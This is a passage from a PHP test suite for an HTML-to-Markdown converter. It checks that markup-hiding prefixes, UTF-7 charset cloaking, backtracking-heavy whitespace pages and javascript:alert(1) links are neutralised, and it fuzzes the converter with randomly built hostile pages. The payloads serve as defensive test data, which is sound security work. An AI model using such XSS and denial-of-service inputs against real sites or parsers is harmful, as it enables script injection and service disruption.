            $uniqueAttributes .= ' ' . strtr(base_convert((string)$attributeNumber, 10, 26), '0123456789', 'qrstuvwxyz');
        }
        $hidingPrefixes = [
            'comment' => '<!-- <x a=" -->',
            'script' => '<script>x = "<x a=\"";</script>',
            'style' => '<style>a::after { content: "<x a=\"" }</style>',
            'textarea' => '<textarea><x a="</textarea>',
            'title' => '<title><x a="</title>',
            'cdata' => '<![CDATA[ <x a=" ]]>',
            'processing instruction' => '<?x <x a=" ?>',
            'doctype' => '<!DOCTYPE html [ <!ENTITY x "<x a="> ]>',
            'bogus end tag' => '</ <x a=" >',
        ];
        foreach ($hidingPrefixes as $prefixName => $hidingPrefix) {
            $startedAt = microtime(true);
            $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown($hidingPrefix . '<p>visible</p><p' . $uniqueAttributes . '>x', 'https://example.com/');
            $this->assertLessThan(1.0, microtime(true) - $startedAt, $prefixName);
            $this->assertTrue($htmlMarkdown->isTruncated, $prefixName);
            $this->assertSame('visible', $htmlMarkdown->markdown, $prefixName);

            $startedAt = microtime(true);
            $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown($hidingPrefix . str_repeat('x<p>', 500000), 'https://example.com/');
            $this->assertLessThan(1.0, microtime(true) - $startedAt, $prefixName . ' tags');
            $this->assertTrue($htmlMarkdown->isTruncated, $prefixName . ' tags');
        }
    }

    public function testNoRegularExpressionRunsOverTheWholeHtml(): void
    {
        // N4: two patterns over the whole page backtracked over white space runs (61 s and 13 s)
        $slowPages = [
            'meta charset runs' => '<p>visible</p>' . str_repeat('<meta charset=' . str_repeat(' ', 256000) . '!><meta charset=x>', 8),
            'doctype white space' => ' <!DOCTYPE' . str_repeat(' ', 2000000),
            'charset at the start' => '<meta charset=' . str_repeat(' ', 1000) . '"utf-8"><p>visible</p>',
        ];
        foreach ($slowPages as $pageName => $html) {
            $startedAt = microtime(true);
            HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/');
            $this->assertLessThan(1.0, microtime(true) - $startedAt, $pageName);
        }
        $this->assertSame('visible', HtmlMarkdownConverter::convertHtmlToMarkdown($slowPages['meta charset runs'], 'https://example.com/')->markdown);
        $this->assertSame('utf-8', HtmlMarkdownConverter::findDeclaredCharsetOfHtml('<meta http-equiv="Content-Type" content="text/html; charset = \' utf-8\'">'));
        $this->assertSame('koi8-r', HtmlMarkdownConverter::findDeclaredCharsetOfHtml("<META\tCHARSET=KOI8-R>"));
        $this->assertNull(HtmlMarkdownConverter::findDeclaredCharsetOfHtml('<metax charset=utf-7><meta name="charset">'));
    }

    public function testACharsetTheConverterDidNotReadCannotSwitchTheParser(): void
    {
        // N5: libxml decoded the page as UTF-7 after a meta charset written with entities
        $cloakedPages = [
            'entity-written meta charset' => '<meta charset="&#117;tf-7"><body><p>+ADw-b+AD4-bold+ADw-/b+AD4-</p>',
            'entity-written http-equiv' => '<meta http-equiv="Content-Type" content="text/html; charset&#61;utf-7"><body><p>+ADw-b+AD4-bold+ADw-/b+AD4-</p>',
        ];
        foreach ($cloakedPages as $pageName => $html) {
            $this->assertSame('\\+ADw-b+AD4-bold+ADw-/b+AD4-', HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/')->markdown, $pageName);
        }
    }

    public function testAFailingRegularExpressionGivesNoUncheckedText(): void
    {
        $htmlMarkdown = FailingRegularExpressionHtmlMarkdownConverter::convertHtmlToMarkdown('<title>t</title><p>[x](javascript:alert(1)) &lt;b&gt;</p>', 'https://example.com/');
        $this->assertSame('', $htmlMarkdown->markdown);
        $this->assertNull($htmlMarkdown->title);
        $this->assertTrue($htmlMarkdown->isTruncated);
        $plainMarkdown = FailingRegularExpressionHtmlMarkdownConverter::convertPlainTextToMarkdown('[x](javascript:alert(1)) <b>', 'https://example.com/');
        $this->assertSame('', $plainMarkdown->markdown);
        $this->assertTrue($plainMarkdown->isTruncated);
    }

    /**
     * A random node of a hostile page: text of hostile fragments, a break, a rule, a comment, an inline element or a
     * block (lists with items, tables with rows and cells).
     */
    protected function generateHostileNode(int $depth): string
    {
        $roll = mt_rand(0, 99);
        if ($depth > 5 || $roll < 35) {
            return $this->generateHostileText();
        }
        if ($roll < 42) {
            return '<br>';
        }
        if ($roll < 44) {
            return '<hr>';
        }
        if ($roll < 47) {
            return '<!-- c -->';
        }
        if ($roll < 72) {
            $tagName = static::INLINE_TAGS[mt_rand(0, count(static::INLINE_TAGS) - 1)];
            $hrefAttribute = $tagName === 'a'
                ? ' href="' . htmlspecialchars(static::HOSTILE_HREFS[mt_rand(0, count(static::HOSTILE_HREFS) - 1)], ENT_QUOTES) . '"'
                : '';
            return "<$tagName$hrefAttribute>" . $this->generateHostileChildren($depth) . "</$tagName>";
        }
        $tagName = static::BLOCK_TAGS[mt_rand(0, count(static::BLOCK_TAGS) - 1)];
        if ($tagName === 'ul' || $tagName === 'ol') {
            $listHtml = "<$tagName>";
            for ($itemCount = mt_rand(1, 3); $itemCount > 0; $itemCount--) {
                $listHtml .= '<li>' . $this->generateHostileChildren($depth) . '</li>';
            }
            return $listHtml . "</$tagName>";
        }
        if ($tagName === 'table') {
            $tableHtml = '<table>';
            for ($rowCount = mt_rand(1, 3); $rowCount > 0; $rowCount--) {
                $tableHtml .= '<tr>';
                for ($cellCount = mt_rand(1, 3); $cellCount > 0; $cellCount--) {
                    $tableHtml .= '<td>' . $this->generateHostileChildren($depth) . '</td>';
                }
                $tableHtml .= '</tr>';
            }
            return $tableHtml . '</table>';
        }
        return "<$tagName>" . $this->generateHostileChildren($depth) . "</$tagName>";
    }

    protected function generateHostileChildren(int $depth): string
    {
        $childrenHtml = '';
        for ($childCount = mt_rand(1, 4); $childCount > 0; $childCount--) {
            $childrenHtml .= $this->generateHostileNode($depth + 1);
        }
        return $childrenHtml;
    }

    protected function generateHostileText(): string
    {
        $text = '';
        for ($fragmentCount = mt_rand(1, 4); $fragmentCount > 0; $fragmentCount--) {
            $text .= static::HOSTILE_FRAGMENTS[mt_rand(0, count(static::HOSTILE_FRAGMENTS) - 1)];
        }
        return htmlspecialchars($text, ENT_QUOTES | ENT_HTML5);
    }
}
